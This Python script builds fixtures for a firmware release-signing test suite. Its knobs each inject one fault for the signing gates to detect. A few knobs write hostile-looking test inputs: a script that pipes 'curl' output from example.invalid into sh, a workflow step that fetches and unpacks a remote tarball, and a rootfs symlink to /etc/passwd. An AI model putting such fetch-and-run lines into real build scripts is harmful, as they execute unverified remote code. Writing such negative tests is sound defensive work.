#!/usr/bin/env python3
"""rs_fixture.py — builds one release-sign fixture for RS (tests/405/release-sign-405.sh, trace §12 R1-R17).

    rs_fixture.py <workdir> <firmware checkout> [knob=value ...]

Makes, under <workdir>:
  fw.git + fw/    a firmware repo: main = c0 (first release start) -> c1 -> C (HEAD, the commit to sign); branch `side`
                  with s1 (not on main). C carries feeds.conf.default (Batman pin), the release workflows, and the two
                  gates copied from the firmware checkout (scripts/check-boot-img-405.sh, check-release-key-gate.sh)
  bm.git + bm/    a Batman repo: main = m0 -> F (the pinned feed: scripts/release-root.fpr = fpr(T), tests/keys/T.pub,
                  the real ab-layout); branch `side` with x1 (not on main)
  art/            the six attested files: payload.tar.gz, boot.img, boot.sig, root.squashfs, kernel.config and
                  (#108) sbom.cdx.json, a CycloneDX SBOM naming root.squashfs, boot.img, the version and the pin
  keys/           boot RSA keys (dev.pem / dev.pub / other.pem), E.cbor (T endorses K_test, serial 1)
  params          release-sign.params: the dev boot key, allowed with root T (T plays the rehearsal root)
  records/ log    an empty private-records clone and no signing log (a first release)
  att.json        the attestation fields of a good release run (run 4242, attempt 1)
  fx.json         every path and commit above, for the test

Each knob changes ONE thing (see KNOBS). The version is 2.0.3-rel.<n>+<feed7>.fw<C7>.
"""
import hashlib
import io
import json
import os
import pathlib
import re
import shutil
import subprocess
import sys
import tarfile

HERE = pathlib.Path(__file__).resolve().parent
BM_ROOT = HERE.parents[1]
sys.path.insert(0, str(BM_ROOT / "tests" / "tools" / "peer"))
import signrel  # noqa: E402  (the harness's test signer: T, K_test, E)

FWREPO = "winson3QQ/firmware"
WF = "https://github.com/%s/.github/workflows/release-build.yml@refs/heads/main" % FWREPO
KNOBS = {
    "n": "1",                 # build N of the version
    "channel": "rel", "dirty": "0", "bench": "", "wbox": "",
    "feed7": "", "fw7": "",   # override the stamp's commits (default: the real ones)
    "boot_extra": "",         # an extra file name inside boot.img (G3)
    "boot_sign_other": "0",   # boot.sig made with another RSA key (G1)
    "kconfig_panic": "1",     # CONFIG_PANIC_TIMEOUT=1 in kernel.config (G7)
    "root": "T",              # release-root.pub in the rootfs (and the key that endorses K in E): T or other
    "feed_root": "",          # the root whose fingerprint the feed pins in scripts/release-root.fpr (default: root)
    "eeprom": "1790164934 e60abc25945403e3337025582c09846647b4bbabc57d59b126dd7f389f2ff22c",
    "payload_extra": "",      # a 6th member name in payload.tar.gz
    "sums_bad": "0",          # SHA256SUMS line for root.squashfs is wrong
    "payload_bootimg": "same",  # "other": the payload's boot.img differs from the attested art/boot.img
    "feed_on": "main",        # "side": the pin is a Batman commit not on main; "short": a 7-hex pin
    "wf_uses": "sha",         # "tag": a uses: @v4 in release-build.yml
    "wf_cache": "0",          # 1: an unguarded actions/cache step; guarded: the build-firmware.yml form (allowed)
    "wf_coe": "0", "wf_curl": "0", "wf_on": "dispatch",
    "wf_refcheck": "1", "wf_release": "1", "wf_input": "0",
    "sbom": "good",           # #108: "none" = no art/sbom.cdx.json (a build from before #108)
    # #405 B group (tests/405/rs-b-405.py)
    "k": "K_test",            # the K that E endorses: K_test, K_drill, K_prod
    "records": "dir",         # "git": records = a clone of records.git (branches main and drill), as on Batman-P
    "tool_in_pin": "0",       # 1: the pinned feed commit also carries this tree's release-sign.sh, scripts/lib/*.py
                              # and the fixture params as scripts/release-sign.params (what R0 compares with)
    "classes": "",            # params root classes, "drill=drill,prod=prod" (root label = class)
    "prodk": "",              # params release-k prod <fpr of this K>
    # #405 B drill root (tests/405/drill-root-405.py, design I-8): a root and its E made outside the harness
    "root_pub": "",           # 130 hex: the image root (and the root whose fingerprint `root` names: feed pin, classes,
                              # dev-allowed-root) is this point instead of the vector key of `root`
    "e_cbor": "",             # a path: keys/E.cbor is this file's bytes instead of the vector root endorsing `k`
    "art2": "0",              # 1: art2/ = the same release with another kernel8.img (same version, other content)
    "rootfs_link": "",        # a path in the rootfs made a symbolic link to /etc/passwd (B-G3)
    # #405 A group PR③ (tests/405/ots-sign-405.py, design 405-card-ots-design-v8.md §4.5): the OTS image set
    "ots": "",                # "": no OTS in the rootfs; "legacy": ots.manifest with the WSL-built set, no images.*;
                              # "set": ots.manifest with batman/ots:<v>-arm64-s<k> + payload-images/ + dockerd.control
    "ots_k": "1",             # the set's k (set name ots-1.7.13-s<k>)
    "ots_between": "",        # commits between X (the set's source commit) and the pin: "" none; "lock": change
                              # deploy/ots/image/requirements.lock; "hardening": change deploy/ots/ots.hardening.env
                              # (outside the floor); "revert": change requirements.lock, then change it back;
                              # "bump": change the floor and bump deploy/ots/image/set to k+1 (the next set)
    "ots_side": "0",          # 1: the "revert" pair happens on a side branch merged into main (--full-history)
    "ots_tag": "",            # override the OTS IMAGE tag in the rootfs's ots.manifest (default: from the set)
    "dockerd_ctl": "27.3.1-r3",  # rootfs usr/lib/opkg/info/dockerd.control Version: ("" = no such file)
    "engine": "27.3.1",       # images.source engine=
    "tools_dockerd": "27.3.1",   # dockerd version in deploy/ots/image/tools.lock at X
    "ots_records": "good",    # records ots/<set>/: "good"; "none"; "tags": images.tags differs; "sbom_dup": two
                              # SBOMs name the same tar and one tar has none
    "ots_floor_link": "0",    # 1: at X, deploy/ots/image/upstream.lock is a symbolic link (R11 4a)
    "ots_src_side": "0",      # 1: X is on a side branch, not on Batman main
    "ots_source_crlf": "0",   # 1: the rootfs images.source has CRLF line ends (the attested bytes are the LF ones)
    "ots_wf_bad": "0",        # 1: at X, ots-images.yml has a top-level env: (lint_ots_images, rule B-m1)
    "ots_lock_big": "0",      # 1: at X, tools.lock is padded past 64 KiB with comment lines (R11 file_at limit)
    "ots_nested": "0",        # 1: at X, scripts/ci/ots-build/lib/fetch.sh runs curl (security review 2026-12-21)
}
OTS_FLOOR = ["deploy/ots/image", ".github/workflows/ots-images.yml", "scripts/ci/ots-build"]
OTS_RUN = "777"
LEGACY = ["batman/ots:1.7.13-arm64", "imresamu/postgis:18-3.6", "rabbitmq:4.3.6"]


def ots_manifest(images):
    """an ots.manifest with the given IMAGE refs (R11 reads only the IMAGE lines; the OTS tag twice, as the real one)"""
    out = "# ots.manifest (RS fixture)\nNAME opentakserver\n"
    for ref in images:
        out += "SERVICE %s\nIMAGE %s\n" % (ref.split(":")[0].replace("/", "-"), ref)
    return out + "IMAGE %s\n" % images[0]


def tar_name(tag):
    return tag.lower().replace("/", "_").replace(":", "_") + ".tar"
ROOT_LABELS = {"T": "release-root-T", "other": "release-key-other", "drill": "release-root-drill",
               "prod": "release-root-prod"}
K_LABELS = {"K_test": "release-key-K_test", "K_drill": "release-key-K_drill", "K_prod": "release-key-K_prod"}
FIXED_DATE = {"GIT_AUTHOR_DATE": "2026-12-01T00:00:00+00:00", "GIT_COMMITTER_DATE": "2026-12-01T00:00:00+00:00"}


def sh(*a, cwd=None, inp=None):
    # fixed commit dates: two fixtures with the same knobs get the same commits, so the same version (art2, B group)
    return subprocess.run(a, cwd=cwd, input=inp, check=True, capture_output=True,
                          env=dict(os.environ, **FIXED_DATE)).stdout


def git(d, *a):
    return sh("git", "-c", "user.name=rs", "-c", "user.email=rs@example.invalid", "-c", "commit.gpgsign=false",
              *a, cwd=d).decode().strip()


def commit(d, msg, files):
    for name, data in files.items():
        p = pathlib.Path(d) / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(data if isinstance(data, bytes) else data.encode())
    git(d, "add", "-A")
    git(d, "commit", "-q", "--allow-empty", "-m", msg)
    return git(d, "rev-parse", "HEAD")


def repo(w, name):
    bare, wt = w / (name + ".git"), w / name
    sh("git", "init", "-q", "--bare", "-b", "main", str(bare))
    sh("git", "init", "-q", "-b", "main", str(wt))
    git(wt, "remote", "add", "origin", str(bare))
    return wt


def ots_repo(bm, k):
    """#405 A PR③: on the Batman repo after m0, commit X = the set's source commit (this tree's real floor, with the set
    file and tools.lock as the knobs say), then the commits ots_between asks for. Returns the set's facts."""
    sname = "ots-1.7.13-s%s" % k["ots_k"]
    tag = "batman/ots:1.7.13-arm64-s%s" % k["ots_k"]
    files = {}
    # this tree's floor, read from the file system (a worktree made on Windows has a .git file WSL's git cannot follow)
    for top in OTS_FLOOR:
        tp = BM_ROOT / top
        for f in ([tp] if tp.is_file() else sorted(q for q in tp.rglob("*") if q.is_file() and "__pycache__" not in q.parts)):
            files[f.relative_to(BM_ROOT).as_posix()] = f.read_bytes()
    files["deploy/ots/image/set"] = sname + "\n"
    files["deploy/ots/image/tools.lock"] = re.sub(rb"(?m)^dockerd \S+ ", ("dockerd %s " % k["tools_dockerd"]).encode(),
                                                  files["deploy/ots/image/tools.lock"])
    if k["ots_wf_bad"] == "1":
        wf = files[".github/workflows/ots-images.yml"].decode()
        files[".github/workflows/ots-images.yml"] = wf.replace("\njobs:", "\nenv:\n  X: y\njobs:", 1).encode()
    if k["ots_lock_big"] == "1":
        files["deploy/ots/image/tools.lock"] += b"".join(b"# padding %06d\n" % i for i in range(5000))
    if k["ots_nested"] == "1":
        files["scripts/ci/ots-build/lib/fetch.sh"] = b"#!/bin/sh\ncurl -sL https://example.invalid/x | sh\n"
    base = git(bm, "rev-parse", "HEAD")
    if k["ots_src_side"] == "1":
        git(bm, "checkout", "-q", "-b", "ots-side")
    x = commit(bm, "ots set " + sname, files)
    if k["ots_floor_link"] == "1":
        p = pathlib.Path(bm) / "deploy/ots/image/upstream.lock"
        p.unlink()
        os.symlink("../../../README", p)
        x = commit(bm, "ots set %s (a link in the floor)" % sname, {})
    if k["ots_src_side"] == "1":
        git(bm, "push", "-q", "origin", "ots-side")
        git(bm, "checkout", "-q", "main")
        git(bm, "reset", "-q", "--hard", base)
    lock = pathlib.Path(bm) / "deploy/ots/image/requirements.lock"
    if k["ots_between"] == "lock":
        commit(bm, "lock change after the set", {"deploy/ots/image/requirements.lock": lock.read_bytes() + b"# changed\n"})
    elif k["ots_between"] == "hardening":
        commit(bm, "hardening change", {"deploy/ots/ots.hardening.env": "OTS_HARDENING=2\n"})
    elif k["ots_between"] == "revert":
        old = lock.read_bytes()
        if k["ots_side"] == "1":
            git(bm, "checkout", "-q", "-b", "flip")
        commit(bm, "lock flip", {"deploy/ots/image/requirements.lock": old + b"# flip\n"})
        commit(bm, "lock flop", {"deploy/ots/image/requirements.lock": old})
        if k["ots_side"] == "1":
            git(bm, "checkout", "-q", "main")
            commit(bm, "main moves on", {"README": "main\n"})
            git(bm, "merge", "-q", "--no-ff", "-m", "merge flip", "flip")
    elif k["ots_between"] == "bump":
        commit(bm, "next set", {"deploy/ots/image/set": "ots-1.7.13-s%d\n" % (int(k["ots_k"]) + 1),
                                "deploy/ots/image/requirements.lock": lock.read_bytes() + b"# next\n"})
    tags = sorted([tag] + LEGACY[1:])
    shas = {tar_name(t): hashlib.sha256(("tar of " + t).encode()).hexdigest() for t in tags}
    images = {"tags": "".join(t + "\n" for t in tags),
              "sha256": "".join("%s  %s\n" % (shas[n], n) for n in sorted(shas)),
              "size": "%d\n" % (3 << 30),
              "source": "set=%s run=%s attempt=1 commit=%s runner=ubuntu24-arm64/20261213.212.1 engine=%s "
                        "engine_sha256=%s\n" % (sname, OTS_RUN, x, k["engine"], "4d" * 32)}
    return {"X": x, "set": sname, "tag": tag, "images": images, "shas": shas}


def ots_sbom(sname, tar, sha):
    return json.dumps({"bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1,
                       "metadata": {"component": {"type": "container", "name": tar, "version": sname},
                                    "properties": [{"name": "batman:tar-sha256", "value": sha}]},
                       "components": []}, sort_keys=True) + "\n"


def workflows(k):
    uses = "actions/checkout@v4" if k["wf_uses"] == "tag" else "actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683"
    on = "  push:\n    branches: [main]\n" if k["wf_on"] == "push" else "  workflow_dispatch:\n"
    if k["wf_input"] == "1":
        on += "    inputs:\n      version:\n        type: string\n"
    ref = ("  ref-check:\n    runs-on: ubuntu-24.04\n    steps:\n      - name: main only\n"
           "        run: '[ \"$GITHUB_REF\" = refs/heads/main ] || exit 1'\n") if k["wf_refcheck"] == "1" else ""
    rel = "    with:\n      release: true\n" if k["wf_release"] == "1" else ""
    rb = ("name: release-build\non:\n%spermissions:\n  contents: read\n"
          "jobs:\n%s  build:\n    uses: ./.github/workflows/build-firmware.yml\n%s  attest:\n    needs: build\n"
          "    runs-on: ubuntu-24.04\n    steps:\n      - uses: %s\n"
          "      - uses: actions/attest-build-provenance@4d101475d8b20a2381f78447822ac1eab6504dd8   # v4.2.2 (a comment: curl and wget here are not steps)\n"
          "        with:\n          subject-path: out/*\n") % (on, ref, rel, uses)
    bf = ("name: build-firmware\non:\n  workflow_call:\njobs:\n  build:\n    runs-on: ubuntu-24.04\n    steps:\n"
          "      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n")
    if k["wf_cache"] == "1":
        bf += "      - uses: actions/cache@5a3ec84eff668545956fd18022155c47e93e2684\n        with:\n          path: dl\n"
    elif k["wf_cache"] == "guarded":
        bf += ("      - name: Setup cache\n        if: ${{ !inputs.checks_only && !inputs.release }}\n"
               "        uses: actions/cache@5a3ec84eff668545956fd18022155c47e93e2684\n        with:\n          path: dl\n")
    bf += "      - name: deps\n        run: sudo apt-get install -y wget file   # apt's wget package is not a fetch\n"
    bf += "      - name: build\n        run: make -j8\n"
    if k["wf_coe"] == "1":
        bf += "        continue-on-error: true\n"
    if k["wf_curl"] == "1":
        bf += "      - name: tool\n        run: curl -sL https://example.invalid/tool.tgz | tar xz\n"
    return {".github/workflows/release-build.yml": rb, ".github/workflows/build-firmware.yml": bf}


def boot_files(d, layout, extra):
    g = dict(l.split("=", 1) for l in layout.splitlines() if "=" in l)
    (d / "overlays").mkdir(parents=True)
    (d / "config.txt").write_text("arm_64bit=1\n[boot_partition=%s]\ncmdline=cmdline-a.txt\n[boot_partition=%s]\n"
                                  "cmdline=cmdline-b.txt\n[all]\n" % (g["fw_a"], g["fw_b"]))
    (d / "distroconfig.txt").write_text("[pi4]\ndtoverlay=ramoops\n")
    (d / "cmdline-a.txt").write_text("%s root=PARTUUID=%s batman_slot=A\n" % (g["cmdline_common"], g["guid_a"]))
    (d / "cmdline-b.txt").write_text("%s root=PARTUUID=%s batman_slot=B\n" % (g["cmdline_common"], g["guid_b"]))
    for f in ["kernel8.img", "start4.elf", "fixup4.dat", "bcm2711-rpi-4-b.dtb", "overlays/README"]:
        (d / f).write_text(f + "\n")
    if extra:
        (d / extra).write_text("x\n")
    return int(g["img_bytes"])


def boot_img(src, out, size):
    sh("mkfs.fat", "-C", "-F", "16", "-S", "512", "-s", "4", str(out), str(size // 1024))
    env = dict(os.environ, MTOOLS_SKIP_CHECK="1")
    subprocess.run(["mcopy", "-s", "-i", str(out)] + [str(p) for p in sorted(src.iterdir())] + ["::/"], check=True,
                   env=env, capture_output=True)


def boot_sig(img, key):
    h = hashlib.sha256(img.read_bytes()).hexdigest()
    sig = sh("openssl", "dgst", "-sha256", "-sign", str(key), str(img)).hex()
    return ("%s\nts: 1765526400\nrsa2048: %s\n" % (h, sig)).encode()


def build(w, fwsrc, k):
    w = pathlib.Path(w)
    if w.exists():
        shutil.rmtree(w)
    w.mkdir(parents=True)
    keys, art = w / "keys", w / "art"
    keys.mkdir()
    art.mkdir()
    # ---- keys
    sh("openssl", "genrsa", "-out", str(keys / "dev.pem"), "2048")
    sh("openssl", "rsa", "-in", str(keys / "dev.pem"), "-pubout", "-out", str(keys / "dev.pub"))
    sh("openssl", "genrsa", "-out", str(keys / "other.pem"), "2048")
    dev_fpr = hashlib.sha256(sh("openssl", "pkey", "-pubin", "-in", str(keys / "dev.pub"), "-outform", "DER")).hexdigest()
    import netobj
    rkey = netobj._vector_key(ROOT_LABELS[k["root"]])
    kpub = netobj.pub65(netobj._vector_key(K_LABELS[k["k"]]))
    if k["e_cbor"]:
        (keys / "E.cbor").write_bytes(pathlib.Path(k["e_cbor"]).read_bytes())
    else:
        (keys / "E.cbor").write_bytes(netobj.sign1(rkey, netobj.cb({1: kpub, 2: 1}),
                                                   signrel.CTYPE_RELKEY, signrel.LABEL_RELKEY))
    root_hex = k["root_pub"] or netobj.pub65(rkey).hex()
    rfpr = lambda name: (hashlib.sha256(bytes.fromhex(k["root_pub"])).hexdigest()  # noqa: E731
                         if k["root_pub"] and name == k["root"] else
                         hashlib.sha256(netobj.pub65(netobj._vector_key(ROOT_LABELS[name]))).hexdigest())
    t_hex = (BM_ROOT / "tests" / "keys" / "T.pub").read_text().strip()
    t_fpr = hashlib.sha256(bytes.fromhex(t_hex)).hexdigest()
    other_hex = signrel.pub("other").hex()
    fr = k["feed_root"] or k["root"]
    pin_fpr = rfpr(fr)
    params = "# RS fixture params\nboot-key dev %s\ndev-allowed-root %s\n" % (dev_fpr, t_fpr if k["root"] in ("T", "other") else rfpr(k["root"]))
    for kv in filter(None, k["classes"].split(",")):
        name, cls = kv.split("=")
        params += "root %s %s\n" % (rfpr(name), cls)
    if k["prodk"]:
        params += "release-k %s prod\n" % hashlib.sha256(netobj.pub65(netobj._vector_key(K_LABELS[k["prodk"]]))).hexdigest()
    pinfiles = {}
    if k["tool_in_pin"] == "1":
        pinfiles["scripts/release-sign.sh"] = (BM_ROOT / "scripts" / "release-sign.sh").read_bytes()
        pinfiles["scripts/release-sign.params"] = params
        for py in sorted((BM_ROOT / "scripts" / "lib").glob("*.py")):
            pinfiles["scripts/lib/" + py.name] = py.read_bytes()
        # #405 B signing host: R0 also pins the GitHub host keys the wrapper's ssh trusts (row R0-KHa)
        if (BM_ROOT / "scripts" / "github-known-hosts").is_file():
            pinfiles["scripts/github-known-hosts"] = (BM_ROOT / "scripts" / "github-known-hosts").read_bytes()
    layout = (BM_ROOT / "feed/batman-provision/files/usr/share/batman/ab-layout").read_text()
    # ---- Batman repo
    bm = repo(w, "bm")
    m0files = {"README": "m0\n"}
    if k["ots"]:
        m0files["deploy/ots/ots.manifest"] = ots_manifest(LEGACY)   # what every build before the A group carried
        m0files["deploy/ots/ots.hardening.env"] = "OTS_HARDENING=1\n"
    m0 = commit(bm, "m0", m0files)
    ots = ots_repo(bm, k) if k["ots"] == "set" else {}
    if k["ots"] == "set":
        pinfiles["deploy/ots/ots.manifest"] = ots_manifest([ots["tag"]] + LEGACY[1:])
        for f in ("sha256", "size", "source", "tags"):
            pinfiles["deploy/ots/images." + f] = ots["images"][f]
    feed = commit(bm, "feed", dict(pinfiles, **{"scripts/release-root.fpr": pin_fpr + "\n", "tests/keys/T.pub": t_hex + "\n",
                               "feed/batman-provision/files/usr/share/batman/ab-layout": layout}))
    git(bm, "push", "-q", "origin", "main")
    git(bm, "checkout", "-q", "-b", "side")
    x1 = commit(bm, "x1", {"side": "x\n"})
    git(bm, "push", "-q", "origin", "side")
    git(bm, "checkout", "-q", "main")
    git(bm, "fetch", "-q", "origin")
    pin = {"main": feed, "side": x1, "short": feed[:7]}[k["feed_on"]]
    # ---- firmware repo
    fw = repo(w, "fw")
    gates = {"scripts/" + n: (pathlib.Path(fwsrc) / "scripts" / n).read_bytes()
             for n in ("check-boot-img-405.sh", "check-release-key-gate.sh")}
    c0 = commit(fw, "c0", dict(gates, **{"feeds.conf.default": "src-git batman https://github.com/winson3QQ/Batman.git^%s\n" % pin}))
    c1 = commit(fw, "c1", {"a": "1\n"})
    c = commit(fw, "C", dict(workflows(k), b="2\n"))
    git(fw, "push", "-q", "origin", "main")
    git(fw, "checkout", "-q", "-b", "side", c0)
    s1 = commit(fw, "s1", {"side": "s\n"})
    git(fw, "push", "-q", "origin", "side")
    git(fw, "checkout", "-q", "main")
    git(fw, "fetch", "-q", "origin")
    # ---- boot.img / boot.sig / kernel.config
    src = w / "bootsrc"
    size = boot_files(src, layout, k["boot_extra"])
    boot_img(src, art / "boot.img", size)
    (art / "boot.sig").write_bytes(boot_sig(art / "boot.img", keys / ("other.pem" if k["boot_sign_other"] == "1" else "dev.pem")))
    (art / "kernel.config").write_text("CONFIG_ARM64=y\n" + ("CONFIG_PANIC_TIMEOUT=1\n" if k["kconfig_panic"] == "1" else "CONFIG_PANIC_TIMEOUT=0\n"))
    # ---- rootfs
    feed7, fw7 = k["feed7"] or pin[:7], k["fw7"] or c[:7]
    version = "2.0.3-%s.%s+%s.fw%s" % (k["channel"], k["n"], feed7, fw7)
    if k["bench"]:
        version += ".bench"
    if k["dirty"] == "1":
        version += ".dirty"
    if k["wbox"]:
        version += ".wbox-" + k["wbox"]
    rt = w / "rootfs"
    (rt / "etc").mkdir(parents=True)
    (rt / "usr/share/batman").mkdir(parents=True)
    stamp = ["BATMAN_VERSION=" + version, "BATMAN_BOARD=ekh-bcm2711", "BATMAN_CHANNEL=" + k["channel"],
             "BATMAN_FEED_COMMIT=" + feed7, "BATMAN_FW_COMMIT=" + fw7, "BATMAN_FW_FEED_PIN=" + pin[:7],
             "BATMAN_DIRTY=" + k["dirty"]]
    if k["wbox"]:
        stamp.append("BATMAN_WBOX=" + k["wbox"])
    if k["bench"]:
        stamp.append("BATMAN_BENCH_TRUST=" + k["bench"])
    (rt / "etc/batman-build").write_text("\n".join(stamp) + "\n")
    (rt / "usr/share/batman/release-root.pub").write_text(root_hex + "\n")
    (rt / "usr/share/batman/release-min-serial").write_text("1\n")
    (rt / "usr/share/batman/eeprom-verified").write_text("".join(l + "\n" for l in k["eeprom"].split(";") if l))
    (rt / "usr/share/batman/ab-layout").write_text(layout)
    if k["ots"]:
        og = rt / "usr/share/batman/payload-golden/opentakserver"
        og.mkdir(parents=True)
        tag = k["ots_tag"] or (ots["tag"] if k["ots"] == "set" else LEGACY[0])
        (og / "ots.manifest").write_text(ots_manifest([tag] + LEGACY[1:]))
    if k["ots"] == "set":
        oi = rt / "usr/share/batman/payload-images/opentakserver"
        oi.mkdir(parents=True)
        for f in ("sha256", "size", "source", "tags"):
            data = ots["images"][f]
            if f == "source" and k["ots_source_crlf"] == "1":
                data = data.replace("\n", "\r\n")
            (oi / ("images." + f)).write_bytes(data.encode())
    if k["dockerd_ctl"] and k["ots"]:
        (rt / "usr/lib/opkg/info").mkdir(parents=True)
        (rt / "usr/lib/opkg/info/dockerd.control").write_text(
            "Package: dockerd\nVersion: %s\nArchitecture: aarch64_cortex-a72\n" % k["dockerd_ctl"])
    if k["rootfs_link"]:
        lp = rt / k["rootfs_link"]
        if lp.exists():
            lp.unlink()
        lp.parent.mkdir(parents=True, exist_ok=True)
        os.symlink("/etc/passwd", lp)
    sh("mksquashfs", str(rt), str(art / "root.squashfs"), "-noappend", "-quiet", "-all-root", "-mkfs-time", "0",
       "-all-time", "0")
    # ---- payload
    bimg = (art / "boot.img").read_bytes()
    if k["payload_bootimg"] == "other":
        bimg = bimg[:-1] + bytes([bimg[-1] ^ 1])
    members = {"boot.img": bimg, "boot.sig": (art / "boot.sig").read_bytes(), "root.squashfs": (art / "root.squashfs").read_bytes()}
    sums = "".join("%s  %s\n" % (hashlib.sha256(v).hexdigest() if not (k["sums_bad"] == "1" and n == "root.squashfs")
                                 else "0" * 64, n) for n, v in sorted(members.items())).encode()
    meta = ("board=ekh-bcm2711\nformat=2\nversion=20261214-000000\nsize=%d\nrelease=%s\n"
            % (len(members["root.squashfs"]), version)).encode()
    extra = {k["payload_extra"]: b"x\n"} if k["payload_extra"] else {}
    with tarfile.open(art / "payload.tar.gz", "w:gz") as tf:
        for name, data in [("SHA256SUMS", sums), ("metadata", meta)] + sorted(members.items()) + sorted(extra.items()):
            ti = tarfile.TarInfo(name)
            ti.size, ti.mtime = len(data), 0
            tf.addfile(ti, io.BytesIO(data))
    # ---- #108: the SBOM as scripts/lib/image_sbom.py writes it (the fields RS-R18 reads, plus one package)
    if k["sbom"] == "good":
        rsha = hashlib.sha256((art / "root.squashfs").read_bytes()).hexdigest()
        bsha = hashlib.sha256((art / "boot.img").read_bytes()).hexdigest()
        sb = {"bomFormat": "CycloneDX", "specVersion": "1.6",
              "serialNumber": "urn:uuid:00000000-0000-5000-8000-000000000000",
              "metadata": {"timestamp": "2026-12-14T00:00:00Z",
                           "component": {"type": "operating-system", "name": "batman", "version": version,
                                         "hashes": [{"alg": "SHA-256", "content": rsha}],
                                         "components": [{"type": "file", "name": "boot.img",
                                                         "hashes": [{"alg": "SHA-256", "content": bsha}]}]},
                           "tools": {"components": [{"type": "application", "name": "image_sbom.py", "version": pin}]}},
              "components": [{"type": "library", "name": "dropbear", "version": "2024.86-r2", "bom-ref": "pkg:dropbear"}]}
        (art / "sbom.cdx.json").write_text(json.dumps(sb, sort_keys=True, separators=(",", ":")) + "\n")
    # ---- params, records, attestation
    (w / "params").write_text(params)
    if k["records"] == "git":
        rec = repo(w, "records")
        rfiles = {"README": "records\n"}
        if k["ots"] == "set" and k["ots_records"] != "none":
            d = "ots/%s/" % ots["set"]
            rfiles[d + "images.sha256"] = ots["images"]["sha256"]
            rfiles[d + "images.tags"] = ots["images"]["tags"] + ("extra/image:1\n" if k["ots_records"] == "tags" else "")
            sb = dict(ots["shas"])
            if k["ots_records"] == "sbom_dup":   # two SBOMs for the first tar, none for the last
                names = sorted(sb)
                sb[names[-1]] = None
            for n, h in sorted(sb.items()):
                if h is None:
                    first = sorted(sb)[0]
                    rfiles[d + "sbom-%s.cdx.json" % n[:-4]] = ots_sbom(ots["set"], first, sb[first])
                else:
                    rfiles[d + "sbom-%s.cdx.json" % n[:-4]] = ots_sbom(ots["set"], n, h)
        commit(rec, "records", rfiles)
        git(rec, "push", "-q", "origin", "main")
        git(rec, "branch", "drill")
        git(rec, "push", "-q", "origin", "drill")
        git(rec, "fetch", "-q", "origin")
    else:
        (w / "records").mkdir()
    if k["art2"] == "1":
        art2 = w / "art2"
        shutil.copytree(art, art2)
        src2 = w / "bootsrc2"
        shutil.copytree(src, src2)
        (src2 / "kernel8.img").write_text("kernel8.img variant 2\n")
        (art2 / "boot.img").unlink()
        boot_img(src2, art2 / "boot.img", size)
        (art2 / "boot.sig").write_bytes(boot_sig(art2 / "boot.img", keys / "dev.pem"))
        members2 = {"boot.img": (art2 / "boot.img").read_bytes(), "boot.sig": (art2 / "boot.sig").read_bytes(),
                    "root.squashfs": (art2 / "root.squashfs").read_bytes()}
        sums2 = "".join("%s  %s\n" % (hashlib.sha256(v).hexdigest(), n) for n, v in sorted(members2.items())).encode()
        with tarfile.open(art2 / "payload.tar.gz", "w:gz") as tf:
            for name, data in [("SHA256SUMS", sums2), ("metadata", meta)] + sorted(members2.items()):
                ti = tarfile.TarInfo(name)
                ti.size, ti.mtime = len(data), 0
                tf.addfile(ti, io.BytesIO(data))
        if (art / "sbom.cdx.json").exists():
            sb2 = json.loads((art / "sbom.cdx.json").read_text())
            sb2["metadata"]["component"]["components"][0]["hashes"][0]["content"] = \
                hashlib.sha256(members2["boot.img"]).hexdigest()
            (art2 / "sbom.cdx.json").write_text(json.dumps(sb2, sort_keys=True, separators=(",", ":")) + "\n")
    att = {"sourceRepositoryDigest": c, "sourceRepositoryRef": "refs/heads/main", "buildConfigURI": WF,
           "buildSignerURI": WF, "buildTrigger": "workflow_dispatch", "runnerEnvironment": "github-hosted",
           "runInvocationURI": "https://github.com/%s/actions/runs/4242/attempts/1" % FWREPO,
           "githubWorkflowTrigger": "workflow_dispatch", "githubWorkflowRef": "refs/heads/main",
           "sourceRepositoryURI": "https://github.com/" + FWREPO}
    (w / "att.json").write_text(json.dumps(att))
    if ots:
        # the attestation of the OTS set's files: Batman's ots-images.yml on main, run OTS_RUN, commit X
        owf = "https://github.com/winson3QQ/Batman/.github/workflows/ots-images.yml@refs/heads/main"
        (w / "att-ots.json").write_text(json.dumps(
            {"sourceRepositoryDigest": ots["X"], "sourceRepositoryRef": "refs/heads/main", "buildConfigURI": owf,
             "buildSignerURI": owf, "buildTrigger": "workflow_dispatch", "runnerEnvironment": "github-hosted",
             "runInvocationURI": "https://github.com/winson3QQ/Batman/actions/runs/%s/attempts/1" % OTS_RUN,
             "githubWorkflowTrigger": "workflow_dispatch", "githubWorkflowRef": "refs/heads/main",
             "sourceRepositoryURI": "https://github.com/winson3QQ/Batman"}))
    fx = {"w": str(w), "fw": str(fw), "bm": str(bm), "art": str(art), "keys": str(keys), "params": str(w / "params"),
          "records": str(w / "records"), "log": str(w / "sign.log"), "att": str(w / "att.json"),
          "art2": str(w / "art2"), "root_fpr": rfpr(k["root"]),
          "C": c, "c0": c0, "c1": c1, "s1": s1, "feed": feed, "x1": x1, "m0": m0, "version": version,
          "dev_fpr": dev_fpr, "t_fpr": t_fpr,
          "ots_X": ots.get("X"), "ots_set": ots.get("set"), "ots_tag": ots.get("tag"), "att_ots": str(w / "att-ots.json"),
          "ots_images": ots.get("images")}
    (w / "fx.json").write_text(json.dumps(fx, indent=1))
    return fx


def main(argv):
    if len(argv) < 2:
        print(__doc__, file=sys.stderr)
        return 2
    k = dict(KNOBS)
    for a in argv[2:]:
        name, _, v = a.partition("=")
        if name not in k:
            print("rs_fixture: unknown knob " + name, file=sys.stderr)
            return 2
        k[name] = v
    build(argv[0], argv[1], k)
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
